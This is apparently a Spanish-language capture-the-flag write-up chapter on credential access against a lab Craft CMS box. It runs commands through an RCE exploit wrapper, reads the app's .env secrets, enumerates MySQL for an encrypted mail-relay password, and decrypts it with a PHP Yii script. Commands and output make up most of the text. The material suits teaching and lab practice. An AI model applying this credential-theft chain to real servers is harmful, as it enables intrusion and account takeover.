# 4 · Credential Access: Unsecured Credentials  (T1552.001)

**Objetivo:** conseguir una credencial *reutilizable* de un usuario real (resultó ser `aporter`).

## 4.1 · Enfoque

`www-data` es un usuario de servicio sin shell útil; necesitamos escalar a un usuario **humano**.

> *"¿Dónde guarda una app web sus secretos?"* → archivos de configuración y base de datos.

## 4.2 · Procedimiento

!!! info "Todo corre a través del RCE de la Táctica 3"
    No hay shell interactivo: **cada comando lo lanzamos con el exploit**, que ejecuta **uno** y
    devuelve su salida. Para no repetir la invocación entera, la abreviamos:
    ```bash
    RCE(){ python3 cve_2026_44011.py -b http://portal.international.htb \
                   -u jenny -p 'Fl1ghtDeck2026!' -c "$1"; }
    ```
    Desde aquí, `RCE '<comando>'` = *"ejecuta esto como www-data y enséñame la salida"*.

1. **Leer el `.env`** de la app (ahí viven los secretos de Craft):
   ```bash
   RCE 'cat /var/www/portal/.env'
   ```
   ```text
   CRAFT_APP_ID=CraftCMS--41606de1-cf7a-4fc5-8b1e-6f746d801adf
   CRAFT_ENVIRONMENT=production
   CRAFT_SECURITY_KEY=IGckihiFK64_lrSgJJ6QLkiPz-ow13Lr      ← la llave que descifra
   CRAFT_DB_SERVER=127.0.0.1
   CRAFT_DB_PORT=3306
   CRAFT_DB_DATABASE=craft
   CRAFT_DB_USER=craftuser
   CRAFT_DB_PASSWORD=CraftDB_pw_2026                        ← creds de la BD
   CRAFT_DB_TABLE_PREFIX=
   ```

2. **Consultar la BD** con esas credenciales. No sabes de antemano qué tabla mirar: primero
    **enumeras** la base y te quedas con la tabla *custom* `htbairways_settings` (cómo, en la nota).
    Guarda, **cifrada**, la contraseña de relay de correo de `aporter`:
    ```bash
    RCE 'mysql -ucraftuser -pCraftDB_pw_2026 craft -e "SELECT * FROM htbairways_settings"'
    ```
    ```text
    id  name               value
    1   mailRelayPassword  u0E7OgbBeWhhPn1Hajs…Nl5w=    ← blob cifrado (base64), no un hash
    2   mailRelayHost      mail.htbairways.htb
    3   mailRelayPort      587
    4   mailRelayUser      aporter                      ← el usuario objetivo
    ```

    ??? note "Cómo llegas a `htbairways_settings`: enumerar la BD"
        No conoces el nombre de la tabla de antemano; lo encuentras listando.

        **1 · ¿Qué bases hay?** Confirmas la de la app (ya la sabías por `CRAFT_DB_DATABASE` del `.env`):
        ```bash
        RCE 'mysql -ucraftuser -pCraftDB_pw_2026 -e "SHOW DATABASES"'
        # information_schema, craft
        ```

        **2 · ¿Qué tablas tiene `craft`?**
        ```bash
        RCE 'mysql -ucraftuser -pCraftDB_pw_2026 craft -e "SHOW TABLES"'
        ```
        Salen unas 75 tablas. No las abres una a una: escaneas los nombres y separas las que **no son
        de Craft**. Las de Craft son plumbing genérico del CMS (`elements`, `entries`, `fields`,
        `sessions`, `users`, `migrations`, `queue`, `projectconfig`…), las mismas en cualquier
        instalación. Las que llevan el **nombre del negocio** no las pone el framework: las escribió
        quien programó este sitio. Aquí destacan dos: `htbairways_settings` y `miles_members`.

        **3 · ¿Por qué `htbairways_settings` y no otra?** Por lo que promete el nombre. `settings` es
        un almacén de configuración, donde una app guarda sus parámetros y, con ellos, secretos
        (claves de API, contraseñas de servicios). `miles_members` (miembros del portal) también es
        custom y merece un vistazo, pero apunta a usuarios, no a credenciales de servicio. Antes de
        volcarla, miras su forma:
        ```bash
        RCE 'mysql -ucraftuser -pCraftDB_pw_2026 craft -e "DESCRIBE htbairways_settings"'
        ```
        Dos columnas, `name` y `value`: es una tabla clave-valor de ajustes. Una de esas claves es
        `mailRelayPassword`. Ahí paras de enumerar y haces el `SELECT` de arriba.

    ??? question "¿Por qué es un valor cifrado y no un hash?"
        El `value` de `mailRelayPassword` es un **blob cifrado** (bytes en base64), **reversible** con
        su llave; no un hash, que sería irreversible por diseño. Lo deduces del uso: la app tiene que
        **autenticarse contra el servidor SMTP** (`mail.htbairways.htb:587`) para enviar correo, y para
        eso necesita la contraseña **en claro**. Cuando un sistema debe recuperar el valor original, lo
        guarda cifrado, no hasheado; un hash solo sirve para comparar (login), no para devolver el
        secreto. Por eso en el paso 3 se descifra con la `CRAFT_SECURITY_KEY`.

3. **Descifrarla.** El `mailRelayPassword` es un blob cifrado; la `CRAFT_SECURITY_KEY` del `.env` lo
    abre con la función nativa de Yii.

    ??? question "¿Cómo sabes que el script de descifrado es ESE? (clic)"
        No se adivina, se **deduce** y se **confirma leyendo el código**, que para eso tienes el RCE.

        **(1) Es cifrado, no hash.** La app necesita la contraseña en claro para autenticarse al SMTP,
        así que el valor tiene que ser reversible. Un hash no se puede deshacer, no serviría.

        **(2) ¿Quién lo cifró y con qué?** No lo adivinas: grepeas el **nombre del ajuste**, lo único
        que conoces con certeza, y caes en el código de la propia app que lo maneja:
        ```bash
        RCE 'grep -rn "mailRelayPassword" /var/www/portal --include=*.php'
        ```
        ```text
        /var/www/portal/modules/htbairways/console/controllers/MilesController.php:90:   * `mailRelayPassword` is a security-key-encrypted blob (base64). Decrypt it
        /var/www/portal/modules/htbairways/console/controllers/MilesController.php:103:  ->decryptByKey(base64_decode($kv['mailRelayPassword']), $securityKey);
        ```
        Dos regalos en una: un comentario de los propios desarrolladores que lo etiqueta como
        "security-key-encrypted blob (base64)", y la línea real que lo descifra. Esa línea 103 te lo
        da todo: `base64_decode` primero, luego `decryptByKey`, con `$securityKey` (la
        `CRAFT_SECURITY_KEY` del `.env`) como llave. No hay nada que adivinar, está escrito ahí.

        **(3) Descifrar es replicar esa línea.** El inverso ya lo escribió la app:
        `decryptByKey(base64_decode($blob), $key)`. Lo copias a un `decrypt.php` que ejecutas tú.

        **(4) ¿Por qué un PHP y no `openssl` o Python?** Porque no es AES genérico: `encryptByKey`
        arma un formato propio (sal + HMAC + IV + cifrado, luego base64) y solo su función par
        `decryptByKey` sabe desarmarlo byte por byte. Reimplementarlo en otro lenguaje se puede, pero
        es inútil cuando la función exacta ya está en `/var/www/portal/vendor`. No es "tiene que ser
        PHP", es "tiene que ser `decryptByKey`"; como vive en PHP dentro del box, corres PHP en el box.

    **(a)** Crea `decrypt.php` con un editor (`nano decrypt.php`). Es **PHP**:
    ```php
    <?php
    require '/var/www/portal/vendor/autoload.php';
    $key = 'IGckihiFK64_lrSgJJ6QLkiPz-ow13Lr';     // CRAFT_SECURITY_KEY (del .env)
    $c   = 'u0E7OgbBeWhhPn1HajsFMDg0ZDJhNzUwZTUyNGMxYjBlZDk0MGFkZWE5MmEyMzc0ZjhmMmM4OGNiNTRiNDAzZTA2YWFjM2U5OWU2YWIzMGUPrGNmIwqUOPL3Y0gahxRF5wvwsBHdA3Pf4+d1XnQ4I3W/cqDF7Pr/58qVfPoNl5w=';  // mailRelayPassword completo (paso 2)
    echo (new yii\base\Security)->decryptByKey(base64_decode($c), $key), "\n";
    ```

    ??? note "¿De dónde sale el `require` del autoloader?"
        `decryptByKey` es de la librería Yii (instalada con Composer), no de PHP. Para usar una clase
        de una librería hay que cargar antes el autoloader de Composer, que siempre está en
        `vendor/autoload.php`. El código de la app no lo pone porque Craft ya lo carga al arrancar; tu
        script corre por fuera de ese arranque, así que lo cargas tú. La ruta sale de la raíz de la app
        (`/var/www/portal`, por el `pwd` y el `.env`), y el grep de antes la confirma: la librería vive
        en `/var/www/portal/vendor/yiisoft/yii2/...`.

    **(b)** Codifícalo en base64 y deja que el RCE lo ejecute en el servidor (se envía a `php` por una
    tubería; sin archivos temporales ni comillas conflictivas):
    ```bash
    B64=$(base64 -w0 decrypt.php)
    RCE "echo $B64 | base64 -d | php"
    ```
    ```text
    [+] Login successful
    Craft version: 5.9.8
    …
    [+] Command output callback received
    command exit code: 0
    command output:
    Skyp0rt_Relay!26
    ```

4. Resultado: **`aporter : Skyp0rt_Relay!26`**.

## 4.3 · Conclusión y lección

!!! warning "La lección central"
    Guardar el dato cifrado **junto a** la llave que lo abre no es seguridad, es **ofuscación**.
    Si controlas el servidor, tienes ambos → descifras.

**Siguiente:** [Táctica 5 · Lateral Movement](05-lateral.md)
